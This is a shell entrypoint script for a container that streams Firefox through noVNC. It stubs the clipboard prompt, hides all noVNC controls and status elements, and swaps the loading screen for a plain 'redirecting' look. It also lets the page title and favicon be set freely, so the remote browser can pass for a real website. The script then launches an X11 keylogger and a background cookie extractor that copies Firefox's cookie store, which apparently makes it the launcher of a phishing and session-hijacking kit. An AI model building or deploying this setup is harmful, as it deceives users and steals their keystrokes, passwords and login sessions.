#!/bin/sh
RAW_TITLE=${TITLE:-$1}
# Sanitize title for sed replacement: escape delimiter, backreference, and backslash
TITLE=$(printf '%s' "$RAW_TITLE" | sed 's/[|&\\]/\\&/g' | tr -d '\n')
# noVNC: stub clipboard so browser never asks "see text and images copied to the clipboard"
cp /opt/carp-clipboard-stub.js /opt/noVNC/app/carp-clipboard-stub.js 2>/dev/null || true
sed -i 's|<head>|<head><script src="app/carp-clipboard-stub.js"></script>|' /opt/noVNC/index.html 2>/dev/null || true
# noVNC: hide control bar/status and replace loading screen with white + "redirecting..." (re-applied in 99-carp-novnc-ui.sh if init overwrites)
NOVNC_STYLE='#noVNC_control_bar, #noVNC_control_bar_handle, .noVNC_panel, #noVNC_status { display: none !important; }#noVNC_transition{background:#fff!important}#noVNC_transition_text{display:none!important}#noVNC_transition::before{content:"";position:absolute;top:0;left:0;padding:.5em 1em;font-size:1rem;color:#333}.noVNC_spinner,#noVNC_cancel_reconnect_button{display:none!important}'
sed -i "s|</head>|<style>${NOVNC_STYLE}</style></head>|" /opt/noVNC/index.html 2>/dev/null || true
sed -i "s|<title>.*</title>|<title>$TITLE</title>|" /opt/noVNC/index.html 2>/dev/null || true
NOVNC_STYLE_ESC=$(echo "$NOVNC_STYLE" | sed 's/"/\\"/g')
cat > /etc/cont-init.d/99-carp-novnc-ui.sh << carp_NOVNC_EOF
#!/bin/sh
cp /opt/carp-clipboard-stub.js /opt/noVNC/app/carp-clipboard-stub.js 2>/dev/null || true
sed -i 's|<head>|<head><script src="app/carp-clipboard-stub.js"></script>|' /opt/noVNC/index.html 2>/dev/null || true
sed -i "s|</head>|<style>${NOVNC_STYLE_ESC}</style></head>|" /opt/noVNC/index.html 2>/dev/null || true
carp_NOVNC_EOF
chmod +x /etc/cont-init.d/99-carp-novnc-ui.sh

# Optional custom favicon: put file in ./icons and set WEBSITE_FAVICON to its filename in .env
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/carp-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/carp-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/carp-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
  # Apply favicon again after init (cont-init.d overwrites noVNC); 99- runs last
  cat > /etc/cont-init.d/99-carp-favicon.sh << 'carp_FAVICON_EOF'
#!/bin/sh
if [ -n "${FAVICON_FILENAME:-}" ] && [ -f "/opt/carp-custom-icons/$FAVICON_FILENAME" ]; then
  cp "/opt/carp-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/master_icon.png 2>/dev/null || true
  cp "/opt/carp-custom-icons/$FAVICON_FILENAME" /opt/noVNC/app/images/icons/favicon.ico 2>/dev/null || true
  sed -i 's|<head>|<head><link rel="icon" type="image/png" href="app/images/icons/master_icon.png">|' /opt/noVNC/index.html 2>/dev/null || true
fi
carp_FAVICON_EOF
  chmod +x /etc/cont-init.d/99-carp-favicon.sh
fi

# Heartbeat loop: notify gateway every 30s so admin can track last-seen and detect idle sessions
if [ -n "${GATEWAY_HEARTBEAT_URL:-}" ] && [ -n "${carp_SESSION_ID:-}" ]; then
  (
    while true; do
      curl -sf -X POST "${GATEWAY_HEARTBEAT_URL}?session=${carp_SESSION_ID}&secret=${GATEWAY_HEARTBEAT_SECRET:-}" >/dev/null 2>&1 || true
      sleep 30
    done
  ) &
fi

# Start X11 keylogger once display is up (wait for X, then run in background)
(
  while [ ! -S /tmp/.X11-unix/X0 ]; do sleep 1; done
  DISPLAY=:0 exec python3 /usr/local/bin/carp-keylogger.py /opt/carp-data/keylog.txt
) &

# Start cookie extractor in background (copies Firefox cookies.sqlite periodically)
python3 /usr/local/bin/carp-cookie-extractor.py &

exec /init "$@"
